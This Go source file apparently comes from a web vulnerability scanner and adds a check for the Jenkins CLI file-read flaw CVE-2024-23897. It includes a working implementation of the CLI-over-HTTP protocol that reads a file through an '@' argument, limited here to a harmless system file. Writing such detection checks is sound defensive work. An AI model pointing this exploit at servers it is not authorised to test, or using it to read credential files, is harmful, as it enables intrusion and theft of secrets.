package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(JenkinsCLI{}) }

const ruleJenkinsCLI = "app.jenkins.cve-2024-23897"

// jenkinsFiles are harmless files with known first lines, on Linux and on
// Windows.
var jenkinsFiles = []struct{ path, line string }{
	{"/proc/sys/kernel/ostype", "Linux"},
	{"C:/Windows/win.ini", "; for 16-bit app support"},
}

// JenkinsCLI checks Jenkins for CVE-2024-23897 (2.441 and earlier, LTS
// 2.426.2 and earlier): its CLI's argument parser (args4j) replaces an
// argument "@<file>" with the file's lines, so a command's error shows a
// file's contents, without credentials (the whole file with Overall/Read,
// the first lines without): the secrets in JENKINS_HOME, and from them
// code execution. Exploited widely since January 2024.
//
// On Jenkins (an X-Jenkins header), it runs the CLI over HTTP (two POSTs
// to /cli sharing a session: one reads the output, one sends the command)
// with who-am-i, which every user may run, and an argument "@" + a file
// whose first line is known and holds nothing secret
// (/proc/sys/kernel/ostype: "Linux"; win.ini on Windows): "No argument is
// allowed: Linux" means the file was read. Validated on 2.441 and 2.442 in
// test/labs/jenkins.
type JenkinsCLI struct{}

func (JenkinsCLI) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.jenkins-cli",
		Name: "Jenkins CLI file read (CVE-2024-23897)",
		Description: "On Jenkins, runs the CLI's who-am-i over HTTP with the argument @/proc/sys/kernel/ostype (win.ini on " +
			"Windows): the file's first line in the error means any file can be read. Reads a harmless file.",
		Phase:         engine.PhaseActive,
		Affects:       []engine.Affected{{Product: "jenkins", Versions: []string{"<2.442"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "jenkins", "java", "disclosure"},
		Rules:         []string{ruleJenkinsCLI},
	}
}

// cliFrame is one frame of Jenkins's plain CLI protocol: the data's
// length, the operation, the data.
func cliFrame(op byte, data []byte) []byte {
	b := binary.BigEndian.AppendUint32(nil, uint32(len(data))) //nolint:gosec // short frames
	b = append(b, op)
	return append(b, data...)
}

// cliString is Java's DataOutputStream.writeUTF of an ASCII string.
func cliString(s string) []byte {
	b := binary.BigEndian.AppendUint16(nil, uint16(len(s))) //nolint:gosec // short strings
	return append(b, s...)
}

// runCLI runs a Jenkins CLI command over HTTP, returning the download
// side's exchange (the command's output frames).
func runCLI(ctx context.Context, env *engine.Env, cli string, args ...string) *httpx.Exchange {
	b := make([]byte, 16)
	_, _ = rand.Read(b)
	h := hex.EncodeToString(b)
	session := h[:8] + "-" + h[8:12] + "-" + h[12:16] + "-" + h[16:20] + "-" + h[20:] // Jenkins wants a UUID
	ctx, cancel := context.WithTimeout(ctx, 30*time.Second)
	defer cancel()
	var wg sync.WaitGroup
	var out *httpx.Exchange
	wg.Add(1)
	go func() {
		defer wg.Done()
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, cli, nil)
		if err != nil {
			return
		}
		req.Header.Set("Session", session)
		req.Header.Set("Side", "download")
		if ex, err := env.HTTP.Do(req); err == nil {
			out = ex
		}
	}()
	time.Sleep(300 * time.Millisecond) // the download side first, as the CLI client does
	var body []byte
	for _, a := range args {
		body = append(body, cliFrame(0, cliString(a))...) // ARG
	}
	body = append(body, cliFrame(2, cliString("UTF-8"))...) // ENCODING
	body = append(body, cliFrame(1, cliString("en"))...)    // LOCALE
	body = append(body, cliFrame(3, nil)...)                // START
	if req, err := http.NewRequestWithContext(ctx, http.MethodPost, cli, bytes.NewReader(body)); err == nil {
		req.Header.Set("Session", session)
		req.Header.Set("Side", "upload")
		req.Header.Set("Content-Type", "application/octet-stream")
		_, _ = env.HTTP.Do(req)
	}
	wg.Wait()
	return out
}

func (JenkinsCLI) Run(ctx context.Context, env *engine.Env) error {
	jenkins := false
	for _, ex := range pages(env) {
		if ex.Response.Header.Get("X-Jenkins") != "" {
			jenkins = true
			break
		}
	}
	if !jenkins {
		return nil
	}
	cli := env.Target.ResolveReference(&url.URL{Path: "/cli", RawQuery: "remoting=false"}).String()
	for _, f := range jenkinsFiles {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		ex := runCLI(ctx, env, cli, "who-am-i", "@"+f.path)
		if ex == nil {
			return nil // no CLI over HTTP
		}
		want := "No argument is allowed: " + f.line
		if !bytes.Contains(ex.Body, []byte(want)) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = "who-am-i @" + f.path
		ev.Highlight = want
		ev.Data = map[string]string{"file": f.path, "shown": "the CLI's error named the file's first line (" +
			strings.TrimSpace(f.line) + "), which the @ argument read"}
		env.Emit(finding.Finding{RuleID: ruleJenkinsCLI, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: cli, Method: http.MethodPost, Parameter: "arg", ParameterIn: "body"},
			Evidence: ev})
		return nil
	}
	return nil
}
